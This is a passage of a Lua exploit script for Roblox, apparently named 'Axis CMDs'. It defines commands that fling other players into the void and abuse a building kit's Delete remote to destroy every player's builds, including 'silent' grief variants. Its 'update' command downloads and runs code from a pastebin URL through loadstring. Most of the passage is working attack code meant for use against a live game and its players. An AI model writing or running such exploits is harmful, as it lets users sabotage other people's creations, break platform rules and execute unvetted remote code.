      table.insert(gtargs, v.Name)
    end
    vfling(gtargs, Vector3.new(0, -9e9, 0), amount and (amount ~= "inf" and tonumber(amount) or math.huge) or 5)
  end,
  des = "Flings a selected player or others into the void.",
  args = "<target>"
}

cmds["goto"] = {
  type = "intcmd",
  aliases = {"tp", "tpto", "teleport", "teleportto"},
  callback = function(targ)
    if targ:lower() ~= "undermap" then
      local target = fgettarg(targ)[1]
      if (not target or not target.Character) then return end
      local hrp = target.Character:FindFirstChild("HumanoidRootPart")
      if not hrp then return end
      player.Character.HumanoidRootPart.AssemblyLinearVelocity = Vector3.zero
      player.Character.HumanoidRootPart.AssemblyAngularVelocity = Vector3.zero
      local cf = hrp.CFrame
      player.Character:PivotTo(cf)
      cmds.desyncpos.sg = cf
      cmds.invis.sg = cf
    else
      player.Character.HumanoidRootPart.AssemblyLinearVelocity = Vector3.zero
      player.Character.HumanoidRootPart.AssemblyAngularVelocity = Vector3.zero
      local cf = CFrame.new(player.Character:GetPivot().Position.X, workspace.Spawn.Position.Y - 4, player.Character:GetPivot().Position.Z)
      player.Character:PivotTo(cf)
      cmds.desyncpos.sg = cf
      cmds.invis.sg = cf
    end
  end,
  des = "Teleports to a selected player, or to underground of the argument is 'undermap'.",
  args = "<target>"
}

cmds["tospawn"] = {
  type = "intcmd",
  aliases = {"tpspawn", "tptospawn", "teleportspawn", "teleporttospawn"},
  callback = function()
    local hrp = player.Character:FindFirstChild("HumanoidRootPart")
    if not hrp then return end
    hrp.AssemblyLinearVelocity = Vector3.zero
    hrp.AssemblyAngularVelocity = Vector3.zero
    local cf = CFrame.new(workspace.Spawn.Position + Vector3.new(0,3,0))
    player.Character:PivotTo(cf)
    cmds.desyncpos.sg = cf
    cmds.invis.sg = cf
  end,
  des = "Teleports to the spawnpoint.",
  args = ""
}

cmds["killbuilding"] = {
  type = "deprecated",
  aliases = {"breakbkit"},
  callback = function()
    local dc = game:GetService("ReplicatedStorage"):FindFirstChild("Brick")
    local char = player.Character
    if not char or not char:FindFirstChild("HumanoidRootPart") then return end
    firev("Delete", {dc, char.HumanoidRootPart.Position}, {"Script", "Event"})
  end,
  des = "Kills building for everyone. Now patched, but back then it was most overpowered. Maji will never forget it's presence...",
  args = ""
}

cmds["deleverything"] = {
  type = "intcmd",
  aliases = {"griefall", "delbuilds", "griefeverything"},
  callback = function()
    local function blocksstillexist(cont)
      if not cont then return false end
      for _, v in ipairs(cont:GetDescendants()) do
        if v:IsA("BasePart") then
          return true
        end
      end
      return false
    end

    local bricks = workspace:FindFirstChild("Bricks")
    if not bricks then return end

    while blocksstillexist(bricks) do
      for _, v in ipairs(bricks:GetDescendants()) do
        if v:IsA("BasePart") and v.Parent then
          task.wait(0.01)
          firev("Delete", {v, player.Character.HumanoidRootPart.Position}, {"Script", "Event"})
        end
      end
      task.wait()
    end
  end,
  des = "Deletes every build including yours. This command is there if you want to do '!grief all' but can't because there is no all argument. Requires Delete in Bkit the whole time.",
  args = ""
}

cmds["silentdeleverything"] = {
  type = "intcmd",
  aliases = {"silentgriefall", "silentdelbuilds", "silentgriefeverything", "sgriefall", "sdelbuilds", "sgriefeverything", "sdeleverything"},
  callback = function()
    local function blocksstillexist(cont)
      if not cont then return false end
      for _, v in ipairs(cont:GetDescendants()) do
        if v:IsA("BasePart") then
          return true
        end
      end
      return false
    end

    local bricks = workspace:FindFirstChild("Bricks")

    sfirev("Delete", {player.Character.HumanoidRootPart:FindFirstChild("Brick"), player.Character.HumanoidRootPart.Position}, {"Script", "Event"})
    task.wait(0.1)
    while blocksstillexist(bricks) do
      for _, v in ipairs(bricks:GetDescendants()) do
        if v:IsA("BasePart") and v.Parent then
          task.wait(0.01)
          sfirev("Delete", {v, player.Character.HumanoidRootPart.Position}, {"Script", "Event"})
        end
      end
      task.wait()
    end
  end,
  des = "Deletes every build including yours. This command is there if you want to do '!grief all' but can't because there is no all argument. Requires Delete in Bkit the whole time.",
  args = ""
}

cmds["grief"] = {
  type = "intcmd",
  aliases = {"delbuild", "griefbuild"},
  callback = function(targ)
    local function fgetmodel(name)
      if not name then return {} end
      name = name:lower()

      if name == "me" then
        return {workspace.Bricks:FindFirstChild(player.Name)}

      elseif name == "others" then
        local t = {}
        for _, v in ipairs(workspace.Bricks:GetChildren()) do
          if v.Name ~= player.Name and v:IsA("Model")  then
            t[#t+1] = v
          end
        end
        return t

      elseif name == "random" then
        local p = workspace.Bricks:GetChildren()
        if #p == 0 then return {} end
        return {p[math.random(1, #p)]}

      else
        local t
        for _, v in ipairs(workspace.Bricks:GetChildren()) do
          if v.Name:lower():sub(1, #name) == name and v:isA("Model") then
            t = v
            break
          end
        end
        if not t then
          displaysystem("<font color='rgb(255,0,0)'>Error: Target not found. Please enter a valid target or the prefix of the target username.</font>")
        end
        return t and {t} or {}
      end
  end
    local mtarg = fgetmodel(targ)[1]
    local function blocksstillexist(cont)
      if not cont then return false end
      for _, v in ipairs(cont:GetDescendants()) do
        if v:IsA("BasePart") then
          return true
        end
      end
      return false
    end

    sfirev("Delete", {player.Character.HumanoidRootPart:FindFirstChild("Brick"), player.Character.HumanoidRootPart.Position}, {"Script", "Event"})
    task.wait(0.1)

    if targ ~= "others" then
      while blocksstillexist(mtarg) do
        for _, v in ipairs(mtarg:GetDescendants()) do
          if v:IsA("BasePart") and v.Parent then
            task.wait(0.01)
            sfirev("Delete", {v, player.Character.HumanoidRootPart.Position}, {"Script", "Event"})
          end
        end
        task.wait()
      end
    else
      while blocksstillexist(workspace.Bricks) do
        for _, v in ipairs(workspace.Bricks:GetDescendants()) do
          if v:IsA("BasePart") and (v.Parent and (v.Parent.Name ~= player.Name)) then
            task.wait(0.01)
            sfirev("Delete", {v, player.Character.HumanoidRootPart.Position}, {"Script", "Event"})
          end
        end
        task.wait()
      end
    end
  end,
  des = "Deletes all builds of selected target. Requires Delete in Bkit the whole time.",
  args = "<target name>"
}

cmds["setprefix"] = {
  type = "intcmd",
  aliases = {},
  callback = function(inpprefix)
    if inpprefix and #inpprefix > 0 then
      prefix = inpprefix
    end
  end,
  des = "Set a prefix (Warning: it must be atleast one character. You cannot pass blank or whitespace).",
  args = "<prefix>"
}

local flingers = {}

cmds["chatflingers"] = {
  type = "intcmd",
  aliases = {},
  callback = function()
    local res = "[Axis] Flingers: "
    for _, p in pairs(flingers) do
      if p.Parent then res ..= p.DisplayName .. ", " end
    end

    chat(res:sub(1, #res - 2))
  end,
  des = "Chats all detected flingers for everyone to see.",
  args = ""
}

cmds["fixdbot"] = {
  type = "intcmd",
  aliases = {},
  callback = function(inpprefix)
    cmds["donatebot"].cansend = true
  end,
  des = "Fixes Donate Bot if it glitches out in any way.",
  args = ""
}

cmds["disablesound"] = {
  type = "intcmd",
  aliases = {"delsound"},
  callback = function(targ)
    local targs = fgettarg(targ)
    for _, v in pairs(targs) do
      local char = v.Character
      local dc = char and char:FindFirstChild("HumanoidRootPart") and char.HumanoidRootPart.Brick
      if not dc or not char or not char:FindFirstChild("HumanoidRootPart") then return end
      firev("Delete", {dc, char.HumanoidRootPart.Position}, {"Script", "Event"})
      task.wait(0.2)
    end
  end,
  des = "Deletes the 'Brick' sound you find when you use the Build, Delete, Shape and Sign if the selected character rig type is R15. Requires Delete in Bkit.",
  args = "<target name>"
}

cmds["globaldelsound"] = {
  type = "intcmd",
  aliases = {"gdelsound"},
  callback = function()
    for _, v in pairs(players:GetPlayers()) do
      local char = v.Character
      local dc = char.HumanoidRootPart:FindFirstChild("Brick")
      firev("Delete", {dc, player.Character.HumanoidRootPart.Position}, {"Script", "Event"})
      task.wait(0.1)
    end
    firev("Delete", {game:GetService("StarterPlayer").StarterCharacterScripts.ToHRP:FindFirstChild("Brick"), player.Character.HumanoidRootPart.Position}, {"Script", "Event"})
  end,
  des = "Permanently disables the 'Brick' sound you find when you use the Build, Delete, Shape and Sign if the selected character rig type is R15 for everyone and new players. Reuires Delete in Bkit.",
  args = ""
}

local cmdbar 
if getgenv().configs.autoshowcmdbar then
  cmdbar = Instance.new("TextBox", Instance.new("ScreenGui", game.CoreGui))
  cmdbar.Parent.Name = "CMD Bar"
  cmdbar.Name = "Input"
  cmdbar.Size = UDim2.new(0.5, 0, 0.1, 0)
  cmdbar.Draggable = true
  cmdbar.Text = "Command Bar"
end

cmds["destroycmds"] = {
  type = "intcmd",
  aliases = {},
  callback = function(targ)
    con1:Disconnect();con2:Disconnect();chathook:Disconnect();barhook:Disconnect();cmdbar.Parent:Destroy()
  end,
  des = "Disables the Axis CMDs script. Permanently destroyed until re-execution.",
  args = ""
}

cmds["setconfig"] = {
  type = "intcmd",
  aliases = {},
  callback = function(configname, value)
    local config = getgenv().configs[configname:lower()]
    if not config then displaysystem("<font color='rgb(255,0,0)'>Error: Did not find any configs with the config name '" .. configname .. "'. Please enter a valid config or check for any typos.</font>") return end
    local gcon = getdatatypeconvertfunc(typeof(config))

    getgenv().configs[configname:lower()] = gcon(value)
  end,
  des = "Sets a configuration for Axis CMDs.",
  args = "<config>, <value>"
}

cmds["addconfig"] = {
  type = "intcmd",
  aliases = {},
  callback = function(configname, ...)
    local config = getgenv().configs[configname:lower()]
    if not config then displaysystem("<font color='rgb(255,0,0)'>Error: Did not find any configs with the config name '" .. configname .. "'. Please enter a valid config or check for any typos.") return end
    if typeof(config) ~= "table" then displaysystem("<font color='rgb(255,0,0)'>Error: '" .. configname .. "' is not a table.</font>") return end
    getgenv().configs[configname:lower()] = {{...}, table.unpack(config)}
  end,
  des = "Adds a configuration for Axis CMDs.",
  args = "<config>, <args>"
}

cmds["update"] = {
  type = "intcmd",
  aliases = {"updatescript"},
  callback = function(targ)
    con1:Disconnect();con2:Disconnect();chathook:Disconnect();barhook:Disconnect();cmdbar.Parent:Destroy()
    loadstring(game:HttpGet("https://pastebin.com/raw/HDWj6BBw", true))()
  end,
  des = "Disables the Axis CMDs script, and re-executes with the latest version of the script.",
  args = ""
}

cmds["removeflinger"] = {
  type = "intcmd",
  aliases = {},
  callback = function(targ)
    local gtarg = fgettarg(targ)
    for _, v in pairs(gtarg) do 
      local newflin
... (5 KB left)